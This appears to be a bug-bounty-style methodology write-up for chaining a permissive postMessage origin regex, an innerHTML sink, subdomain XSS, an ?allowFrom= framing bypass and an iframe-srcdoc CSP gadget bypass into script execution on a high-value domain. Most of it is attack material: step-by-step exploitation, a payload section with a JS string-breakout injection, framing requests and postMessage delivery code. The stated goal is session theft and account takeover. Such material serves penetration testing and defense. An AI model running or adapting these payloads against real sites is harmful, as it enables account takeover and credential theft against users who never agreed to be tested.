# postMessage + innerHTML Sink + CSP Bypass via Whitelisted Subdomain Gadget XSS Chain

## Overview

Chains multiple low-severity weaknesses → full XSS on high-value domain. No single issue critical alone:

1. XSS on weaker subdomain (`info.target.example.com`) — server-side JS block injection
2. PostMessage listener on primary domain with insufficient origin checking
3. CSP bypass using Bootstrap 3.3.7 JSONP/Angular gadgets on whitelisted subdomains
4. Iframe allowlist bypass via `?allowFrom=` parameter
5. innerHTML sink exploited via postMessage payload

**Severity:** P2 — XSS on high-value domain via chained weaknesses

---

## Indicators of Vulnerability

- Target page registers `message` listener, acts on `event.data` without strict origin validation
- Origin allowlist uses regex wildcard (`*.target.example.com`) vs exact domain set
- Listener passes message data into DOM sink (`innerHTML`, `document.write`, `eval`)
- Target page accepts `?allowFrom=` dynamically setting `X-Frame-Options`
- CSP `script-src` whitelists broad subdomain range hosting JSONP endpoints / vuln JS frameworks
- Any whitelisted subdomain runs Angular 1.x, Bootstrap 3.x with Angular, or exposes JSONP callback
- Any whitelisted subdomain reflects user input into JS context without escaping

---

## Exploitation Methodology

### 1. Identify postMessage Listener

Inspect JS bundles for `addEventListener("message", ...)`. Trace handler → understand which `event.data` properties read + how origin validated.

```javascript
window.addEventListener("message", obj.events.window.message, false);
```

Regex-based wildcard allowlist = attack surface:

```javascript
// Allows any subdomain of target1.com or target2.com — overly broad
'prod': new RegExp('^(https:\\/\\/)(([\\w]+(-[\\w]+)*)\\.)*( target1|target2)(\\.com)$')
```

Any matching subdomain (including weaker, less-audited) can send trusted messages.

### 2. Locate innerHTML Sink

Trace handler to where `event.data` writes to DOM:

```javascript
obj.actions = {
    'loginWidget': function(e) {
        var params = e.data.params;
        if (e.data.params.titleText) {
            obj.elements.title.innerHTML = e.data.params.titleText; // sink
        }
    }
}
```

### 3. Find XSS on Whitelisted Origin

Map all subdomains matching origin regex. Test each for reflected/stored XSS. Focus on:

- Older / less-maintained subdomains (`info`, `dev`, `qa`, `staging`)
- ASPX, PHP, legacy apps reflecting form parameters
- Pages echoing user input inside `<script>`

```javascript
// Server renders user input into script block without escaping
var fieldValue = '<REFLECTED_INPUT_HERE>';
```

Payload:
```
test';alert(document.domain);//
```

Apps with static anti-CSRF tokens (static ASPX ViewState) → XSS triggerable cross-origin via CSRF.

### 4. Bypass X-Frame-Options

```
GET /auth/login/widget?allowFrom=https://info.target.example.com HTTP/1.1
Host: connect.secure.target.example.com

HTTP/1.1 200 OK
x-frame-options: ALLOW-FROM https://info.target.example.com
```

Auth widget embeddable inside iframe served from XSS page → zero-interaction postMessage delivery.

### 5. Bypass CSP via Whitelisted Subdomain Gadgets

```
script-src 'nonce-RANDOM' 'self' https://*.target1.example.com https://*.target2.example.com ...
```

`<script>alert(1)</script>` via innerHTML blocked → enum whitelisted subdomains for:

- **JSONP endpoints** — user-controlled callback wrapped in function call
- **Angular 1.x** — `ng-app` template injection bypasses CSP via Angular's sandbox
- **Bootstrap 3.3.7 with Angular** — template injection via Bootstrap data attributes

**Bridge from innerHTML to script execution via `iframe srcdoc`:**

Scripts injected via `innerHTML` after page load don't execute. But `<iframe srcdoc="...">` creates new isolated DOM context where `<script>` tags execute:

```html
<!-- Injected via innerHTML — srcdoc creates fresh context; script executes -->
<iframe srcdoc="<script src='//whitelisted-subdomain.target.example.com/path/to/angular-app.js'></script>"></iframe>
```

Script loaded from whitelisted subdomain executes under parent window's origin → CSP bypass complete.

### 6. Full Chain

1. Victim visits attacker page
2. Attacker page embeds auth widget via `?allowFrom=` to permit framing from XSS subdomain:
   ```
   https://connect.secure.target.example.com/auth/login/widget?allowFrom=https://info.target.example.com
   ```
3. Attacker page triggers XSS on `info.target.example.com` (CSRF if ViewState static, or direct iframe)
4. XSS on `info.target.example.com` sends postMessage to auth iframe — origin check passes
5. Handler writes attacker `titleText` to `innerHTML`:
   ```html
   <iframe srcdoc="<script src='//whitelisted-subdomain.target.example.com/angular-bootstrap.js'></script>"></iframe>
   ```
6. Angular/Bootstrap/JSONP gadget evaluates arbitrary JS, bypassing CSP
7. JS executes in context of `connect.secure.target.example.com`

---

## Payloads

### Origin Regex (overly broad)

```javascript
'prod': new RegExp('^(https:\\/\\/)(([\\w]+(-[\\w]+)*)\\.)*( target1|target2)(\\.com)$')
```

### innerHTML Sink

```javascript
obj.actions = {
    'loginWidget': function(e) {
        var params = e.data.params;
        if (e.data.params.titleText) {
            obj.elements.title.innerHTML = e.data.params.titleText; // sink
        }
    }
}
```

### JS String Injection

```javascript
// Payload breaks out of server-rendered string literal
test';alert(document.domain);//
```

### X-Frame-Options Bypass

```
GET /auth/login/widget?allowFrom=https://info.target.example.com HTTP/1.1
```

### iframe srcdoc CSP Bypass (injected via innerHTML)

```html
<iframe srcdoc="<script src='//whitelisted-subdomain.target.example.com/vendor/angular.min.js'></script>"></iframe>
```

### postMessage Delivery (from XSS subdomain)

```javascript
var targetFrame = window.parent;
targetFrame.postMessage({
    params: {
        titleText: '<iframe srcdoc="<script src=\'//whitelisted-subdomain.target.example.com/vendor/angular.min.js\'></script>"></iframe>'
    }
}, 'https://connect.secure.target.example.com');
```

---

## Validation

Confirm each link independently:

1. **postMessage listener** — DevTools/static analysis, trace handler
2. **Origin regex bypass** — construct subdomain satisfying regex; confirm handler processes messages
3. **innerHTML sink** — send `<b>test</b>` in titleText, confirm renders
4. **XSS on whitelisted subdomain** — confirm JS string injection executes; verify `document.domain`
5. **X-Frame-Options bypass** — confirm `?allowFrom=` reflects origin; embed widget in iframe from XSS subdomain
6. **CSP gadget** — load Angular/Bootstrap/JSONP gadget, confirm `{{7*7}}` → `49` or JSONP fires
7. **iframe srcdoc execution** — inject srcdoc via innerHTML, confirm gadget script executes
8. **Full chain** — assemble; confirm JS in context of high-value domain

**Impact:** Arbitrary JS on high-value domain → session token theft, ATO, credential harvesting.

---

## Key Takeaways

- postMessage wildcard `*.target.example.com` → map all subdomains; weakest = entry point
- `?allowFrom=` or similar dynamic `X-Frame-Options` often accepts any domain on server allowlist including XSS subdomains
- innerHTML sink + strict CSP → pivot to JSONP / Angular 1.x / Bootstrap 3.x on any CSP-whitelisted host
- Dev/staging subdomains run older library versions — check `-dev`, `-qa`, `-staging`
- Static anti-CSRF tokens (static ViewState in ASPX) → CSRF-trigger XSS, no user interaction
- `iframe srcdoc` bypasses `<script>` execution restriction after `DOMContentLoaded` — reliable innerHTML→script bridge
